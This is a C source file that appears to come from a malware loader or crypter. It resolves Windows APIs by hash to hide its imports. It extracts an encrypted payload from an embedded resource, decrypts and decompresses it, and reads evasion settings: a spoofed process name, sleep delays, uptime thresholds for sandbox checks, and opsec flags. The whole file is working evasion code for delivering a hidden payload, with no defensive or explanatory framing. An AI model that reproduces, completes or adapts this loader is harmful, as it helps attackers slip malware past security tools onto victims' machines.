#include "Payload.h"
#include "Common.h"
#include "ApiHashing.h"
#include "..\Engine\PayloadEnvelope.h"

typedef HRSRC   (WINAPI *pfnFindResourceW)(HMODULE, LPCWSTR, LPCWSTR);
typedef HGLOBAL (WINAPI *pfnLoadResource)(HMODULE, HRSRC);
typedef LPVOID  (WINAPI *pfnLockResource)(HGLOBAL);
typedef DWORD   (WINAPI *pfnSizeofResource)(HMODULE, HRSRC);
typedef LPVOID  (WINAPI *pfnVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL    (WINAPI *pfnVirtualFree)(LPVOID, SIZE_T, DWORD);
typedef BOOL    (WINAPI *pfnEnumResourceNamesW)(HMODULE, LPCWSTR, ENUMRESNAMEPROCW, LONG_PTR);

#define RESOLVE_API(TYPE, HMOD, HASH) ((TYPE)GetProcAddressH(HMOD, HASH))

static BOOL CALLBACK EnumRcDataId(HMODULE hModule, LPCWSTR lpType, LPWSTR lpName, LONG_PTR lParam)
{
    (void)hModule; (void)lpType;
    if (HIWORD(lpName) == 0) { *(WORD*)lParam = LOWORD(lpName); return FALSE; }
    return TRUE;
}

BOOL GetPayloadFromResource(PBYTE*  ppPayloadCipher,
                             PDWORD  pdwPayloadCipherSize,
                             PDWORD  pdwMutatedStubSize,
                             PDWORD  pdwOriginalDecompressedSize,
                             PAYLOAD_FOOTER* pFooter,
                             BYTE    dll_indices[3],
                             DWORD*  pdwExportHash,
                             LPCSTR* ppExportArg,
                             LPCSTR* ppSpoofExe,
                             LPCSTR* ppSemaphoreName,
                             DWORD*  pdwSleepFwdMs,
                             DWORD*  pdwUptimeMin,
                             DWORD*  pdwHammerMs,
                             DWORD*  pdwOpsecFlags,
                             PDWORD  pdwError)
{
    HMODULE hKernel32 = GetModuleHandleH(g_Hash_kernel32);
    if (!hKernel32) { if (pdwError) *pdwError = 99; return FALSE; }

    pfnFindResourceW  pFindResourceW  = RESOLVE_API(pfnFindResourceW,  hKernel32, g_Hash_FindResourceW);
    pfnLoadResource   pLoadResource   = RESOLVE_API(pfnLoadResource,   hKernel32, g_Hash_LoadResource);
    pfnLockResource   pLockResource   = RESOLVE_API(pfnLockResource,   hKernel32, g_Hash_LockResource);
    pfnSizeofResource pSizeofResource = RESOLVE_API(pfnSizeofResource, hKernel32, g_Hash_SizeofResource);
    pfnVirtualAlloc   pVirtualAlloc   = RESOLVE_API(pfnVirtualAlloc,   hKernel32, g_Hash_VirtualAlloc);
    pfnVirtualFree    pVirtualFree    = RESOLVE_API(pfnVirtualFree,    hKernel32, g_Hash_VirtualFree);

    if (!pFindResourceW)  { if (pdwError) *pdwError = 90; return FALSE; }
    if (!pLoadResource)   { if (pdwError) *pdwError = 91; return FALSE; }
    if (!pLockResource)   { if (pdwError) *pdwError = 92; return FALSE; }
    if (!pSizeofResource) { if (pdwError) *pdwError = 93; return FALSE; }
    if (!pVirtualAlloc || !pVirtualFree) { if (pdwError) *pdwError = 94; return FALSE; }

    pfnEnumResourceNamesW pEnumResourceNames =
        RESOLVE_API(pfnEnumResourceNamesW, hKernel32, g_Hash_EnumResourceNamesW);
    if (!pEnumResourceNames) { if (pdwError) *pdwError = 95; return FALSE; }

    WORD resId = 0;
    pEnumResourceNames(NULL, (LPCWSTR)10 /* RT_RCDATA */, EnumRcDataId, (LONG_PTR)&resId);
    if (!resId) { if (pdwError) *pdwError = 100; return FALSE; }

    HRSRC hRes = pFindResourceW(NULL, MAKEINTRESOURCEW(resId), (LPCWSTR)10 /* RT_RCDATA */);
    if (!hRes) { if (pdwError) *pdwError = 100; return FALSE; }

    HGLOBAL hGlob = pLoadResource(NULL, hRes);
    if (!hGlob) { if (pdwError) *pdwError = 101; return FALSE; }

    BYTE* fileBuffer = (BYTE*)pLockResource(hGlob);
    DWORD fileSize   = pSizeofResource(NULL, hRes);
    if (!fileBuffer || fileSize < sizeof(PAYLOAD_FOOTER) + 1) {
        if (pdwError) *pdwError = 102;
        return FALSE;
    }

    DWORD err = 0;
    PAYLOAD_FOOTER footer;
    SIZE_T encodedSize = 0;
    if (!PayloadFormat_LocateFooter(fileBuffer, fileSize, &footer, &encodedSize, &err)) {
        if (pdwError) *pdwError = err ? err : 103;
        return FALSE;
    }

    SIZE_T decodedSize = PayloadFormat_DecodedSize(&footer);
    if (decodedSize == 0 || decodedSize > 0xFFFFFFFFu) {
        if (pdwError) *pdwError = 104;
        return FALSE;
    }

    BYTE* decoded = (BYTE*)pVirtualAlloc(NULL, decodedSize, MEM_COMMIT | MEM_RESERVE,
                                         PAGE_READWRITE);
    if (!decoded) { if (pdwError) *pdwError = 106; return FALSE; }

    if (!PayloadFormat_DecodeRecords(fileBuffer, encodedSize, &footer,
                                     decoded, decodedSize, &err)) {
        pVirtualFree(decoded, 0, MEM_RELEASE);
        if (pdwError) *pdwError = err ? err : 104;
        return FALSE;
    }

    SIZE_T controlCipherSize = (SIZE_T)footer.control_plain_len + POLY_AEAD_TAG_LEN;
    SIZE_T payloadCipherSize = (SIZE_T)footer.payload_plain_len + POLY_AEAD_TAG_LEN;
    if (controlCipherSize > 0xFFFFFFFFu || payloadCipherSize > 0xFFFFFFFFu) {
        custom_memset(decoded, 0, decodedSize);
        pVirtualFree(decoded, 0, MEM_RELEASE);
        if (pdwError) *pdwError = 104;
        return FALSE;
    }
    BYTE* controlCipher = decoded;
    BYTE* payloadCipher = decoded + controlCipherSize;

    static PAYLOAD_METADATA_V2 s_meta;
    if (!PayloadFormat_OpenControl(&footer, controlCipher, &s_meta, &err)) {
        custom_memset(decoded, 0, decodedSize);
        pVirtualFree(decoded, 0, MEM_RELEASE);
        if (pdwError) *pdwError = err ? err : 107;
        return FALSE;
    }

    BYTE* payloadCopy = (BYTE*)pVirtualAlloc(NULL, payloadCipherSize,
                                             MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!payloadCopy) {
        custom_memset(decoded, 0, decodedSize);
        pVirtualFree(decoded, 0, MEM_RELEASE);
        if (pdwError) *pdwError = 106;
        return FALSE;
    }

    custom_memcpy(payloadCopy, payloadCipher, payloadCipherSize);
    custom_memset(decoded, 0, decodedSize);
    pVirtualFree(decoded, 0, MEM_RELEASE);

    *ppPayloadCipher           = payloadCopy;
    *pdwPayloadCipherSize      = (DWORD)payloadCipherSize;
    *pdwMutatedStubSize        = s_meta.stub_size;
    *pdwOriginalDecompressedSize = s_meta.orig_size;
    *pFooter                   = footer;

    dll_indices[0] = s_meta.dll_idx[0];
    dll_indices[1] = s_meta.dll_idx[1];
    dll_indices[2] = s_meta.dll_idx[2];

    if (pdwExportHash)   *pdwExportHash   = s_meta.export_hash;
    if (ppExportArg)     *ppExportArg     = s_meta.export_arg;
    if (ppSpoofExe)      *ppSpoofExe      = s_meta.spoof_exe;
    if (ppSemaphoreName) *ppSemaphoreName = s_meta.semaphore_name[0] ? s_meta.semaphore_name : NULL;
    if (pdwSleepFwdMs)   *pdwSleepFwdMs   = s_meta.sleep_fwd_ms;
    if (pdwUptimeMin)    *pdwUptimeMin    = s_meta.uptime_min;
    if (pdwHammerMs)     *pdwHammerMs     = s_meta.hammer_ms;
    if (pdwOpsecFlags)   *pdwOpsecFlags   = s_meta.flags;

    return TRUE;
}

typedef LONG (NTAPI *pRtlDecompressBuffer_t)(USHORT, PUCHAR, ULONG, PUCHAR, ULONG, PULONG);

BOOL DecompressPayload(const BYTE* inBuffer, ULONG inSize, BYTE** outBuffer, ULONG outExpectedSize) {
    HMODULE hNtdll = GetModuleHandleH(g_Hash_ntdll);
    if (!hNtdll) return FALSE;

    pRtlDecompressBuffer_t pDecompress = RESOLVE_API(pRtlDecompressBuffer_t, hNtdll, g_Hash_RtlDecompressBuffer);
    if (!pDecompress) return FALSE;

    HMODULE hKernel32 = GetModuleHandleH(g_Hash_kernel32);
    pfnVirtualAlloc pVirtualAlloc = RESOLVE_API(pfnVirtualAlloc, hKernel32, g_Hash_VirtualAlloc);
    pfnVirtualFree pVirtualFree = RESOLVE_API(pfnVirtualFree, hKernel32, g_Hash_VirtualFree);

    if (!pVirtualAlloc || !pVirtualFree) return FALSE;

    *outBuffer = (BYTE*)pVirtualAlloc(NULL, outExpectedSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!*outBuffer) return FALSE;

    ULONG finalDecompressedSize = 0;
    LONG status = pDecompress(
        0x0002, /* COMPRESSION_FORMAT_LZNT1 */
        (PUCHAR)*outBuffer,
        outExpectedSize,
        (PUCHAR)inBuffer,
        inSize,
        &finalDecompressedSize
    );

    if (status != 0 || finalDecompressedSize != outExpectedSize) {
        pVirtualFree(*outBuffer, 0, MEM_RELEASE);
        *outBuffer = NULL;
        return FALSE;
    }

    return TRUE;
}
